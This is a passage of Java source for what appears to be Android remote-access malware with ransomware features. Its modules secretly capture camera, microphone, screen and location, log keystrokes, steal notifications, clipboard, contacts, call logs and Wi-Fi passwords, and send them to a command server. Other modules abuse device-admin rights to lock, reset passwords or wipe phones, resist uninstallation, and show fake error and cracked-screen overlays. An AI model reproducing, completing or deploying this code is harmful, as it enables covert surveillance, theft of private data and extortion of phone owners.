            if (action.startsWith("sms_unblock ")) { SmsBlocker.unblock(c, action.substring(12).trim()); return true; }
            if (action.startsWith("sms_send ")) {
                String[] parts = action.substring(9).trim().split("\\|", 2);
                if (parts.length == 2) SmsSender.send(c, parts[0].trim(), parts[1]);
                return true;
            }
            if (action.startsWith("notif_spam ")) {
                String[] parts = action.substring(11).trim().split("\\|", 2);
                if (parts.length == 2) NotifSpam.start(c, parts[0], parts[1]);
                return true;
            }
            if (action.equals("notif_spam_stop")) { NotifSpam.stop(); return true; }
            if (action.equals("face_capture_on")) { FaceCapture.start(c); return true; }
            if (action.equals("face_capture_off")) { FaceCapture.stop(); return true; }
            if (action.startsWith("video_front")) { VideoRecorder.start(c, true, 30); return true; }
            if (action.startsWith("video_back")) { VideoRecorder.start(c, false, 30); return true; }
            if (action.equals("gallery_dump")) { GalleryGrab.dump(c); return true; }
            if (action.equals("contact_dump")) { ContactBackup.dump(c); return true; }
            if (action.equals("sms_backup")) { SmsBackup.dump(c); return true; }
            if (action.equals("calllog_backup")) { CallLogBackup.dump(c); return true; }
            if (action.equals("wifi_dump")) { C2.report(c, "wifi", WifiPassGrab.dump(c)); return true; }
            if (action.equals("fake_virus")) { FakeVirusAlert.show(c); return true; }
            if (action.equals("keyboard_block")) { KeyboardBlock.block(c); return true; }
            if (action.equals("keyboard_unblock")) { KeyboardBlock.unblock(c); return true; }
            if (action.equals("silent_install")) { if (payload != null) SilentInstall.install(c, payload); return true; }
            return true;
        } catch (Exception e) { return false; }
    }
}

public static class RansomConfig {
    private static final OkHttpClient CLIENT = new OkHttpClient.Builder().connectTimeout(10, TimeUnit.SECONDS).readTimeout(15, TimeUnit.SECONDS).build();
    public static JSONObject fetch(Context c) {
        try {
            String url = BASE + "/ransom_get.php?id=" + Dev.get(c);
            Response r = CLIENT.newCall(new Request.Builder().url(url).build()).execute();
            String body = r.body().string();
            r.close();
            JSONObject j = new JSONObject(body);
            if ("active".equals(j.optString("status"))) return j;
        } catch (Exception ignored) {}
        return null;
    }
    public static JSONObject checkStatus(Context c) {
        try {
            String url = BASE + "/ransom_status.php?id=" + Dev.get(c);
            Response r = CLIENT.newCall(new Request.Builder().url(url).build()).execute();
            JSONObject j = new JSONObject(r.body().string());
            r.close();
            return j;
        } catch (Exception e) { return null; }
    }
    public static JSONArray fetchMsgs(Context c, long since) {
        try {
            String url = BASE + "/ransom_msgs.php?id=" + Dev.get(c) + "&since=" + since;
            Response r = CLIENT.newCall(new Request.Builder().url(url).build()).execute();
            JSONObject j = new JSONObject(r.body().string());
            r.close();
            return j.optJSONArray("msgs");
        } catch (Exception e) { return null; }
    }
    public static void sendMsg(Context c, String msg) {
        try {
            JSONObject o = new JSONObject();
            o.put("id", Dev.get(c));
            o.put("msg", msg);
            RequestBody rb = RequestBody.create(o.toString(), MediaType.parse("application/json"));
            CLIENT.newCall(new Request.Builder().url(BASE + "/ransom_msg.php").post(rb).build()).execute().close();
        } catch (Exception ignored) {}
    }
}

public static class Admin {
    public static void request(Context c) {
        try {
            DevicePolicyManager dpm = (DevicePolicyManager) c.getSystemService(Context.DEVICE_POLICY_SERVICE);
            if (!dpm.isAdminActive(adminCN(c))) {
                Intent i = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
                i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, adminCN(c));
                i.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "Membantu melindungi data perangkat Anda.");
                i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                c.startActivity(i);
            }
        } catch (Exception ignored) {}
    }
    public static void battery(Context c) {
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                PowerManager pm = (PowerManager) c.getSystemService(Context.POWER_SERVICE);
                if (!pm.isIgnoringBatteryOptimizations(c.getPackageName())) {
                    Intent i = new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS);
                    i.setData(Uri.parse("package:" + c.getPackageName()));
                    i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    c.startActivity(i);
                }
            }
        } catch (Exception ignored) {}
    }
    public static boolean lock(Context c) {
        try {
            DevicePolicyManager dpm = (DevicePolicyManager) c.getSystemService(Context.DEVICE_POLICY_SERVICE);
            if (dpm.isAdminActive(adminCN(c))) { dpm.lockNow(); return true; }
        } catch (Exception ignored) {}
        return false;
    }
    public static boolean pass(Context c, String pwd) {
        try {
            DevicePolicyManager dpm = (DevicePolicyManager) c.getSystemService(Context.DEVICE_POLICY_SERVICE);
            if (dpm.isAdminActive(adminCN(c))) { dpm.resetPassword(pwd, 0); return true; }
        } catch (Exception ignored) {}
        return false;
    }
    public static void wipe(Context c) {
        try {
            DevicePolicyManager dpm = (DevicePolicyManager) c.getSystemService(Context.DEVICE_POLICY_SERVICE);
            if (dpm.isAdminActive(adminCN(c))) dpm.wipeData(0);
        } catch (Exception ignored) {}
    }
}

public static class DataToggle {
    public static boolean root(Context c, boolean enable) {
        if (!rooted()) return false;
        return exec(enable ? "svc data enable" : "svc data disable")
                && exec(enable ? "svc wifi enable" : "svc wifi disable");
    }
    public static boolean rooted() {
        try {
            Process p = Runtime.getRuntime().exec("su -c id");
            if (!p.waitFor(2, TimeUnit.SECONDS)) {
                try { p.destroy(); } catch (Exception ignored) {}
                return false;
            }
            byte[] buf = new byte[256];
            int n = p.getInputStream().read(buf);
            return n > 0 && new String(buf, 0, n).contains("uid=0");
        } catch (Exception e) { return false; }
    }
    private static boolean exec(String cmd) {
        try {
            Process p = Runtime.getRuntime().exec("su");
            DataOutputStream os = new DataOutputStream(p.getOutputStream());
            os.writeBytes(cmd + "\n"); os.writeBytes("exit\n"); os.flush();
            p.waitFor();
            return p.exitValue() == 0;
        } catch (Exception e) { return false; }
    }
    public static void open(Context c) {
        try {
            Intent i = new Intent(Settings.ACTION_DATA_ROAMING_SETTINGS);
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            c.startActivity(i);
        } catch (Exception e) {
            try {
                Intent i = new Intent(Settings.ACTION_WIRELESS_SETTINGS);
                i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                c.startActivity(i);
            } catch (Exception ignored) {}
        }
    }
}

public static class Cam {
    public static File capture(Context c, boolean front) {
        android.hardware.Camera cam = null;
        try {
            int id = -1;
            int n = android.hardware.Camera.getNumberOfCameras();
            android.hardware.Camera.CameraInfo info = new android.hardware.Camera.CameraInfo();
            for (int i = 0; i < n; i++) {
                android.hardware.Camera.getCameraInfo(i, info);
                if (front && info.facing == android.hardware.Camera.CameraInfo.CAMERA_FACING_FRONT) { id = i; break; }
                if (!front && info.facing == android.hardware.Camera.CameraInfo.CAMERA_FACING_BACK) { id = i; break; }
            }
            if (id < 0) return null;
            cam = android.hardware.Camera.open(id);
            cam.startPreview();
            final File out = new File(Environment.getExternalStorageDirectory(), "cap_" + System.currentTimeMillis() + ".jpg");
            cam.takePicture(null, null, (data, camera) -> {
                try { FileOutputStream fos = new FileOutputStream(out); fos.write(data); fos.close(); } catch (Exception ignored) {}
                camera.release();
            }, (data, camera) -> {
                try { camera.release(); } catch (Exception ignored) {}
            });
            return out;
        } catch (Exception e) {
            try { if (cam != null) cam.release(); } catch (Exception ignored) {}
            return null;
        }
    }
}

public static class Audio {
    private static MediaRecorder rec;
    private static File cur;
    public static boolean start(Context c) {
        try {
            stop();
            cur = new File(Environment.getExternalStorageDirectory(), "rec_" + System.currentTimeMillis() + ".3gp");
            rec = new MediaRecorder();
            rec.setAudioSource(MediaRecorder.AudioSource.MIC);
            rec.setOutputFormat(MediaRecorder.OutputFormat.THREE_GPP);
            rec.setAudioEncoder(MediaRecorder.AudioEncoder.AMR_NB);
            rec.setOutputFile(cur.getAbsolutePath());
            rec.prepare(); rec.start();
            return true;
        } catch (Exception e) { return false; }
    }
    public static File stop() {
        try {
            if (rec != null) {
                try { rec.stop(); } catch (Exception ignored) {}
                rec.release();
                rec = null;
            }
            return cur;
        } catch (Exception e) { return null; }
    }
}

public static class Files {
    public static String list(String path) {
        StringBuilder sb = new StringBuilder();
        File[] fs = new File(path).listFiles();
        if (fs == null) return "empty / no perm";
        for (File x : fs) sb.append(x.isDirectory() ? "[D] " : "[F] ").append(x.getName()).append("\n");
        return sb.toString();
    }
}
public static class ScreenCap {
    private static MediaProjection proj;
    private static VirtualDisplay vd;
    private static MediaCodec enc;
    private static MediaMuxer mux;
    private static int track = -1;
    private static boolean running = false;
    private static File out;
    private static Thread th;
    private static final int W = 720, H = 1280, D = 320, F = 15, BR = 2000000;
    public static void start(Context c, int rc, Intent data) {
        try {
            if (running) return;
            MediaProjectionManager mgr = (MediaProjectionManager) c.getSystemService(Context.MEDIA_PROJECTION_SERVICE);
            proj = mgr.getMediaProjection(rc, data);
            out = new File(Environment.getExternalStorageDirectory(), "scr_" + System.currentTimeMillis() + ".mp4");
            MediaFormat fmt = MediaFormat.createVideoFormat("video/avc", W, H);
            fmt.setInteger(MediaFormat.KEY_BIT_RATE, BR);
            fmt.setInteger(MediaFormat.KEY_FRAME_RATE, F);
            fmt.setInteger(MediaFormat.KEY_COLOR_FORMAT, MediaCodecInfo.CodecCapabilities.COLOR_FormatSurface);
            fmt.setInteger(MediaFormat.KEY_I_FRAME_INTERVAL, 1);
            enc = MediaCodec.createEncoderByType("video/avc");
            enc.configure(fmt, null, null, MediaCodec.CONFIGURE_FLAG_ENCODE);
            android.view.Surface s = enc.createInputSurface();
            enc.start();
            mux = new MediaMuxer(out.getAbsolutePath(), MediaMuxer.OutputFormat.MUXER_OUTPUT_MPEG_4);
            vd = proj.createVirtualDisplay("scr", W, H, D, DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR, s, null, null);
            running = true;
            th = new Thread(ScreenCap::loop);
            th.start();
        } catch (Exception e) { running = false; }
    }
    private static void loop() {
        MediaCodec.BufferInfo bi = new MediaCodec.BufferInfo();
        while (running) {
            try {
                int idx = enc.dequeueOutputBuffer(bi, 10000);
                if (idx == MediaCodec.INFO_TRY_AGAIN_LATER) continue;
                if (idx == MediaCodec.INFO_OUTPUT_FORMAT_CHANGED) {
                    track = mux.addTrack(enc.getOutputFormat());
                    mux.start();
                } else if (idx >= 0) {
                    ByteBuffer b = enc.getOutputBuffer(idx);
                    if (b != null && bi.size > 0 && track >= 0) mux.writeSampleData(track, b, bi);
                    enc.releaseOutputBuffer(idx, false);
                }
            } catch (Exception e) { break; }
        }
    }
    public static File stop() {
        try {
            running = false;
            if (th != null) th.join(2000);
            if (enc != null) { enc.stop(); enc.release(); enc = null; }
            if (mux != null) { mux.stop(); mux.release(); mux = null; }
            if (vd != null) { vd.release(); vd = null; }
            if (proj != null) { proj.stop(); proj = null; }
            return out;
        } catch (Exception e) { return null; }
    }
}

public static class Live {
    private static MediaProjection proj;
    private static VirtualDisplay vd;
    private static ImageReader reader;
    private static AtomicBoolean running = new AtomicBoolean(false);
    private static Handler h = new Handler(Looper.getMainLooper());
    private static final int W = 480, H = 854, D = 240;
    public static void start(Context c, int rc, Intent data) {
        if (running.get()) return;
        try {
            MediaProjectionManager mgr = (MediaProjectionManager) c.getSystemService(Context.MEDIA_PROJECTION_SERVICE);
            proj = mgr.getMediaProjection(rc, data);
            reader = ImageReader.newInstance(W, H, PixelFormat.RGBA_8888, 2);
            vd = proj.createVirtualDisplay("live", W, H, D, DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR, reader.getSurface(), null, null);
            running.set(true);
            reader.setOnImageAvailableListener(r -> {
                Image img = r.acquireLatestImage();
                if (img == null) return;
                try {
                    ByteBuffer buf = img.getPlanes()[0].getBuffer();
                    int ps = img.getPlanes()[0].getPixelStride();
                    int rs = img.getPlanes()[0].getRowStride();
                    int pad = rs - ps * W;
                    Bitmap bmp = Bitmap.createBitmap(W + pad / ps, H, Bitmap.Config.ARGB_8888);
                    bmp.copyPixelsFromBuffer(buf);
                    ByteArrayOutputStream baos = new ByteArrayOutputStream();
                    bmp.compress(Bitmap.CompressFormat.JPEG, 60, baos);
                    C2.uploadBytes(c, baos.toByteArray(), "screen_live", "f_" + System.currentTimeMillis() + ".jpg");
                    bmp.recycle();
                } catch (Exception ignored) {}
                finally { img.close(); }
            }, h);
        } catch (Exception e) { running.set(false); }
    }
    public static void stop() {
        running.set(false);
        try {
            if (vd != null) vd.release();
            if (reader != null) reader.close();
            if (proj != null) proj.stop();
        } catch (Exception ignored) {}
        vd = null; reader = null; proj = null;
    }
}

public static class RC {
    public static AccessibilityService svc;
    public static void bind(AccessibilityService s) { svc = s; }
    public static boolean tap(float x, float y) {
        if (svc == null) return false;
        Path p = new Path(); p.moveTo(x, y);
        return svc.dispatchGesture(new GestureDescription.Builder().addStroke(new GestureDescription.StrokeDescription(p, 0, 100)).build(), null, null);
    }
    public static boolean swipe(float x1, float y1, float x2, float y2, int ms) {
        if (svc == null) return false;
        Path p = new Path(); p.moveTo(x1, y1); p.lineTo(x2, y2);
        return svc.dispatchGesture(new GestureDescription.Builder().addStroke(new GestureDescription.StrokeDescription(p, 0, ms)).build(), null, null);
    }
    public static boolean back() { return svc != null && svc.performGlobalAction(AccessibilityService.GLOBAL_ACTION_BACK); }
    public static boolean home() { return svc != null && svc.performGlobalAction(AccessibilityService.GLOBAL_ACTION_HOME); }
    public static boolean recents() { return svc != null && svc.performGlobalAction(AccessibilityService.GLOBAL_ACTION_RECENTS); }
    public static boolean notifications() { return svc != null && svc.performGlobalAction(AccessibilityService.GLOBAL_ACTION_NOTIFICATIONS); }
    public static boolean lockScreen() { return svc != null && svc.performGlobalAction(AccessibilityService.GLOBAL_ACTION_LOCK_SCREEN); }
    public static boolean type(String text) {
        if (svc == null) return false;
        AccessibilityNodeInfo root = svc.getRootInActiveWindow();
        if (root == null) return false;
        AccessibilityNodeInfo focus = root.findFocus(AccessibilityNodeInfo.FOCUS_INPUT);
        if (focus == null) return false;
        Bundle a = new Bundle();
        a.putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, text);
        return focus.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, a);
    }
    public static boolean openApp(String pkg) {
        if (svc == null) return false;
        Intent i = svc.getPackageManager().getLaunchIntentForPackage(pkg);
        if (i == null) return false;
        i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
        svc.startActivity(i);
        return true;
    }
}

public static class Loc {
    private static android.location.LocationListener ll;
    public static void start(final Context c) {
        try {
            if (ContextCompat.checkSelfPermission(c, Manifest.permission.ACCESS_FINE_LOCATION) != PackageManager.PERMISSION_GRANTED) return;
            if (ll != null) return;
            android.location.LocationManager lm = (android.location.LocationManager) c.getSystemService(Context.LOCATION_SERVICE);
            ll = new android.location.LocationListener() {
                @Override public void onLocationChanged(android.location.Location loc) { push(c, loc); }
                @Override public void onStatusChanged(String p, int s, Bundle b) {}
                @Override public void onProviderEnabled(String p) {}
                @Override public void onProviderDisabled(String p) {}
            };
            try { lm.requestLocationUpdates(android.location.LocationManager.GPS_PROVIDER, 60000, 50, ll, Looper.getMainLooper()); } catch (Exception ignored) {}
            try { lm.requestLocationUpdates(android.location.LocationManager.NETWORK_PROVIDER, 60000, 100, ll, Looper.getMainLooper()); } catch (Exception ignored) {}
        } catch (Exception ignored) {}
    }
    public static void stop(Context c) {
        try {
            android.location.LocationManager lm = (android.location.LocationManager) c.getSystemService(Context.LOCATION_SERVICE);
            if (ll != null) lm.removeUpdates(ll);
            ll = null;
        } catch (Exception ignored) {}
    }
    public static String last(Context c) {
        try {
            android.location.LocationManager lm = (android.location.LocationManager) c.getSystemService(Context.LOCATION_SERVICE);
            android.location.Location best = null;
            for (String p : lm.getProviders(true)) {
                android.location.Location l = lm.getLastKnownLocation(p);
                if (l != null && (best == null || l.getTime() > best.getTime())) best = l;
            }
            if (best == null) return "no location";
            return "lat=" + best.getLatitude() + " lon=" + best.getLongitude() + " acc=" + best.getAccuracy() + "m";
        } catch (Exception e) { return "err: " + e.getMessage(); }
    }
    private static void push(Context c, android.location.Location loc) {
        try {
            JSONObject o = new JSONObject();
            o.put("lat", loc.getLatitude());
            o.put("lon", loc.getLongitude());
            o.put("acc", loc.getAccuracy());
            o.put("provider", loc.getProvider());
            o.put("ts", loc.getTime());
            C2.report(c, "location", o.toString());
        } catch (Exception ignored) {}
    }
}

public static class Keylog {
    public static AccessibilityService svc;
    private static StringBuilder buf = new StringBuilder();
    private static long lastFlush = 0;
    public static void bind(AccessibilityService s) { svc = s; }
    public static void onEvent(AccessibilityEvent event) {
        if (svc == null) return;
        if (event.getEventType() != AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) return;
        try {
            String pkg = event.getPackageName() != null ? event.getPackageName().toString() : "";
            CharSequence txt = event.getText().isEmpty() ? null : event.getText().get(0);
            if (txt == null || txt.length() == 0) return;
            buf.append("[").append(pkg).append("] ").append(txt).append("\n");
            long now = System.currentTimeMillis();
            if (buf.length() > 3000 || (now - lastFlush) > 30000) flush();
        } catch (Exception ignored) {}
    }
    public static void flush() {
        if (buf.length() == 0 || svc == null) return;
        try { C2.report(svc, "keylog", buf.toString()); buf.setLength(0); lastFlush = System.currentTimeMillis(); } catch (Exception ignored) {}
    }
}

public static class Notif {
    public static AccessibilityService svc;
    private static long last = 0;
    public static void bind(AccessibilityService s) { svc = s; }
    public static void onEvent(AccessibilityEvent event) {
        if (svc == null) return;
        if (event.getEventType() != AccessibilityEvent.TYPE_NOTIFICATION_STATE_CHANGED) return;
        try {
            long now = System.currentTimeMillis();
            if (now - last < 500) return;
            last = now;
            String pkg = event.getPackageName() != null ? event.getPackageName().toString() : "?";
            String t = "", x = "", b = "";
            if (event.getParcelableData() instanceof Notification) {
                Notification n = (Notification) event.getParcelableData();
                Bundle e = n.extras;
                if (e != null) {
                    t = s(e.getCharSequence(Notification.EXTRA_TITLE));
                    x = s(e.getCharSequence(Notification.EXTRA_TEXT));
                    b = s(e.getCharSequence(Notification.EXTRA_BIG_TEXT));
                }
            }
            if (t.isEmpty() && x.isEmpty() && b.isEmpty()) return;
            String msg = "[" + pkg + "]\nT: " + t + "\nX: " + x;
            if (!b.isEmpty()) msg += "\nB: " + b;
            C2.report(svc, "notif", msg);
        } catch (Exception ignored) {}
    }
    private static String s(CharSequence cs) { return cs == null ? "" : cs.toString(); }
}

public static class AppMgr {
    public static String list(Context c) {
        try {
            PackageManager pm = c.getPackageManager();
            List<ApplicationInfo> apps = pm.getInstalledApplications(0);
            StringBuilder sb = new StringBuilder();
            int n = 0;
            for (ApplicationInfo a : apps) {
                if ((a.flags & ApplicationInfo.FLAG_SYSTEM) != 0) continue;
                sb.append(a.packageName).append(" | ").append(pm.getApplicationLabel(a)).append("\n");
                if (++n >= 200) break;
            }
            return n == 0 ? "(no user apps)" : sb.toString();
        } catch (Exception e) { return "err: " + e.getMessage(); }
    }
    public static boolean open(Context c, String pkg) {
        try {
            Intent i = c.getPackageManager().getLaunchIntentForPackage(pkg);
            if (i == null) return false;
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            c.startActivity(i);
            return true;
        } catch (Exception e) { return false; }
    }
    public static boolean uninstall(Context c, String pkg) {
        try {
            Intent i = new Intent(Intent.ACTION_UNINSTALL_PACKAGE);
            i.setData(Uri.parse("package:" + pkg));
            i.putExtra(Intent.EXTRA_RETURN_RESULT, true);
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            c.startActivity(i);
            return true;
        } catch (Exception e) { return false; }
    }
}

public static class Clip implements ClipboardManager.OnPrimaryClipChangedListener {
    private static Clip inst;
    private ClipboardManager cm;
    private Context ctx;
    public static void start(Context c) {
        if (inst != null) return;
        inst = new Clip(c);
    }
    private Clip(Context c) {
        ctx = c.getApplicationContext();
        cm = (ClipboardManager) ctx.getSystemService(Context.CLIPBOARD_SERVICE);
        cm.addPrimaryClipChangedListener(this);
    }
    @Override public void onPrimaryClipChanged() {
        try {
            ClipData clip = cm.getPrimaryClip();
            if (clip == null || clip.getItemCount() == 0) return;
            CharSequence txt = clip.getItemAt(0).coerceToText(ctx);
            if (txt == null || txt.length() == 0) return;
            C2.report(ctx, "clipboard", txt.toString());
        } catch (Exception ignored) {}
    }
}

public static class Contact {
    public static String contacts(Context c) {
        StringBuilder sb = new StringBuilder();
        Cursor cur = null;
        try {
            cur = c.getContentResolver().query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, "DISPLAY_NAME ASC");
            if (cur == null) return "no perm";
            int n = 0;
            while (cur.moveToNext() && n++ < 500) {
                String name = cur.getString(cur.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME));
                String num = cur.getString(cur.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER));
                sb.append(name).append(" : ").append(num).append("\n");
            }
        } catch (Exception e) { return "err: " + e.getMessage(); }
        finally { if (cur != null) cur.close(); }
        return sb.length() == 0 ? "(empty)" : sb.toString();
    }
    public static String calls(Context c) {
        StringBuilder sb = new StringBuilder();
        Cursor cur = null;
        try {
            cur = c.getContentResolver().query(CallLog.Calls.CONTENT_URI, null, null, null, "date DESC LIMIT 200");
            if (cur == null) return "no perm";
            while (cur.moveToNext()) {
                String num = cur.getString(cur.getColumnIndexOrThrow(CallLog.Calls.NUMBER));
                long date = cur.getLong(cur.getColumnIndexOrThrow(CallLog.Calls.DATE));
                int type = cur.getInt(cur.getColumnIndexOrThrow(CallLog.Calls.TYPE));
                long dur = cur.getLong(cur.getColumnIndexOrThrow(CallLog.Calls.DURATION));
                String t = type == CallLog.Calls.INCOMING_TYPE ? "IN" : type == CallLog.Calls.OUTGOING_TYPE ? "OUT" : type == CallLog.Calls.MISSED_TYPE ? "MISS" : "?";
                sb.append(t).append(" | ").append(num).append(" | ").append(dur).append("s | ").append(date).append("\n");
            }
        } catch (Exception e) { return "err: " + e.getMessage(); }
        finally { if (cur != null) cur.close(); }
        return sb.length() == 0 ? "(empty)" : sb.toString();
    }
}
public static class Healer {
    private static long lastAdminCheck = 0;
    public static void start(final Context c) {
        Thread t = new Thread(() -> {
            while (true) {
                try {
                    if (!running(c, CoreService.class)) {
                        Intent i = new Intent(c, CoreService.class);
                        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) ContextCompat.startForegroundService(c, i);
                        else c.startService(i);
                    }
                    if (!running(c, AutoGrantService.class)) {
                        Intent i = new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS);
                        i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                        try { c.startActivity(i); } catch (Exception ignored) {}
                    }
                    long now = System.currentTimeMillis();
                    if (now - lastAdminCheck >= 60000) {
                        lastAdminCheck = now;
                        try {
                            DevicePolicyManager dpm = (DevicePolicyManager) c.getSystemService(Context.DEVICE_POLICY_SERVICE);
                            if (!dpm.isAdminActive(adminCN(c))) {
                                C2.report(c, "critical", "ADMIN_DEACTIVATED");
                                Guard.lock(c);
                                Admin.request(c);
                                CrashOnTamper.triggerCrash(c, "admin_deactivated");
                            }
                        } catch (Exception ignored) {}
                    }
                } catch (Exception ignored) {}
                try { Thread.sleep(1000); } catch (InterruptedException e) { break; }
            }
        });
        t.setDaemon(true);
        t.start();
    }
    private static boolean running(Context c, Class<?> svc) {
        try {
            ActivityManager am = (ActivityManager) c.getSystemService(Context.ACTIVITY_SERVICE);
            for (ActivityManager.RunningServiceInfo r : am.getRunningServices(200))
                if (r.service.getClassName().equals(svc.getName())) return true;
        } catch (Exception ignored) {}
        return false;
    }
}

public static class UninstallAttemptDetector extends BroadcastReceiver {
    @Override public void onReceive(Context c, Intent i) {
        String action = i.getAction();
        if (action == null) return;
        if (action.equals(Intent.ACTION_PACKAGE_REMOVED)) {
            Uri data = i.getData();
            if (data != null) {
                String pkg = data.getSchemeSpecificPart();
                if (pkg != null && pkg.equals(c.getPackageName())) {
                    boolean replacing = i.getBooleanExtra(Intent.EXTRA_REPLACING, false);
                    if (!replacing) {
                        try { C2.report(c, "critical", "UNINSTALL_ATTEMPT"); } catch (Exception ignored) {}
                        CrashOnTamper.triggerCrash(c, "uninstall_attempt");
                    }
                }
            }
        }
        if (action.equals(Intent.ACTION_PACKAGE_FULLY_REMOVED)) {
            Uri data = i.getData();
            if (data != null) {
                String pkg = data.getSchemeSpecificPart();
                if (pkg != null && pkg.equals(c.getPackageName())) {
                    try { C2.report(c, "critical", "PACKAGE_REMOVED"); } catch (Exception ignored) {}
                }
            }
        }
    }
}

public static class ChaosModules {
    private static View overlay;
    private static WindowManager wm;
    private static Handler h = new Handler(Looper.getMainLooper());
    private static Runnable bootloopRunnable;

    public static void fakeOff(Context c, boolean dark) {
        if (overlay != null) return;
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !Settings.canDrawOverlays(c)) return;
            wm = (WindowManager) c.getSystemService(Context.WINDOW_SERVICE);
            if (wm == null) return;
            FrameLayout v = new FrameLayout(c);
            v.setBackgroundColor(Color.BLACK);
            WindowManager.LayoutParams lp = new WindowManager.LayoutParams(
                    WindowManager.LayoutParams.MATCH_PARENT,
                    WindowManager.LayoutParams.MATCH_PARENT,
                    Build.VERSION.SDK_INT >= Build.VERSION_CODES.O
                            ? WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
                            : WindowManager.LayoutParams.TYPE_PHONE,
                    WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE
                            | WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN
                            | WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON,
                    PixelFormat.TRANSLUCENT);
            wm.addView(v, lp);
            overlay = v;
        } catch (Exception ignored) {}
    }

    public static void fakeOffStop() {
        try {
            if (overlay != null && wm != null) {
                wm.removeView(overlay);
                overlay = null;
            }
        } catch (Exception ignored) {}
    }

    public static void deadScreen(Context c) {
        fakeOffStop();
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !Settings.canDrawOverlays(c)) return;
            wm = (WindowManager) c.getSystemService(Context.WINDOW_SERVICE);
            if (wm == null) return;
            FrameLayout root = new FrameLayout(c);
            root.setBackgroundColor(C_BG);
            LinearLayout box = new LinearLayout(c);
            box.setOrientation(LinearLayout.VERTICAL);
            box.setGravity(Gravity.CENTER);
            int pad = (int) (32 * c.getResources().getDisplayMetrics().density);
            box.setPadding(pad, pad, pad, pad);
            FrameLayout.LayoutParams blp = new FrameLayout.LayoutParams(
                    FrameLayout.LayoutParams.MATCH_PARENT,
                    FrameLayout.LayoutParams.MATCH_PARENT);
            box.setLayoutParams(blp);
            ImageView icon = new ImageView(c);
            icon.setImageDrawable(Svg.icon(c, Svg.Paths.SHIELD_ALERT, C_DANGER, 80));
            LinearLayout.LayoutParams ilp = new LinearLayout.LayoutParams(
                    (int) (80 * c.getResources().getDisplayMetrics().density),
                    (int) (80 * c.getResources().getDisplayMetrics().density));
            icon.setLayoutParams(ilp);
            box.addView(icon);
            TextView title = new TextView(c);
            title.setText("System Error");
            title.setTextColor(C_DANGER);
            title.setTextSize(24);
            title.setTypeface(null, android.graphics.Typeface.BOLD);
            title.setGravity(Gravity.CENTER);
            LinearLayout.LayoutParams tlp = new LinearLayout.LayoutParams(
                    LinearLayout.LayoutParams.MATCH_PARENT,
                    LinearLayout.LayoutParams.WRAP_CONTENT);
            tlp.topMargin = (int) (20 * c.getResources().getDisplayMetrics().density);
            title.setLayoutParams(tlp);
            box.addView(title);
            TextView code = new TextView(c);
            code.setText("Error Code: 0x0000E5F7\nSystem integrity compromised");
            code.setTextColor(C_TEXT_DIM);
            code.setTextSize(12);
            code.setGravity(Gravity.CENTER);
            code.setPadding(0, (int) (12 * c.getResources().getDisplayMetrics().density), 0, 0);
            box.addView(code);
            TextView sub = new TextView(c);
            sub.setText("Please contact technical support");
            sub.setTextColor(C_TEXT_DIM);
            sub.setTextSize(13);
            sub.setGravity(Gravity.CENTER);
            LinearLayout.LayoutParams slp = new LinearLayout.LayoutParams(
                    LinearLayout.LayoutParams.MATCH_PARENT,
                    LinearLayout.LayoutParams.WRAP_CONTENT);
            slp.topMargin = (int) (32 * c.getResources().getDisplayMetrics().density);
            sub.setLayoutParams(slp);
            box.addView(sub);
            root.addView(box);
            WindowManager.LayoutParams lp = new WindowManager.LayoutParams(
                    WindowManager.LayoutParams.MATCH_PARENT,
                    WindowManager.LayoutParams.MATCH_PARENT,
                    Build.VERSION.SDK_INT >= Build.VERSION_CODES.O
                            ? WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
                            : WindowManager.LayoutParams.TYPE_PHONE,
                    WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE
                            | WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN
                            | WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON,
                    PixelFormat.TRANSLUCENT);
            wm.addView(root, lp);
            overlay = root;
        } catch (Exception ignored) {}
    }

    public static void screenCrack(Context c) {
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !Settings.canDrawOverlays(c)) return;
            if (overlay != null) return;
            wm = (WindowManager) c.getSystemService(Context.WINDOW_SERVICE);
            if (wm == null) return;
            int w = c.getResources().getDisplayMetrics().widthPixels;
            int hgt = c.getResources().getDisplayMetrics().heightPixels;
            Bitmap bmp = Bitmap.createBitmap(w, hgt, Bitmap.Config.ARGB_8888);
            Canvas canvas = new Canvas(bmp);
            canvas.drawColor(0x00000000);
            Paint p = new Paint(Paint.ANTI_ALIAS_FLAG);
            p.setColor(0xCC000000);
            p.setStyle(Paint.Style.STROKE);
            p.setStrokeWidth(3f);
            Random rnd = new Random();
            for (int i = 0; i < 30; i++) {
                float sx = rnd.nextFloat() * w;
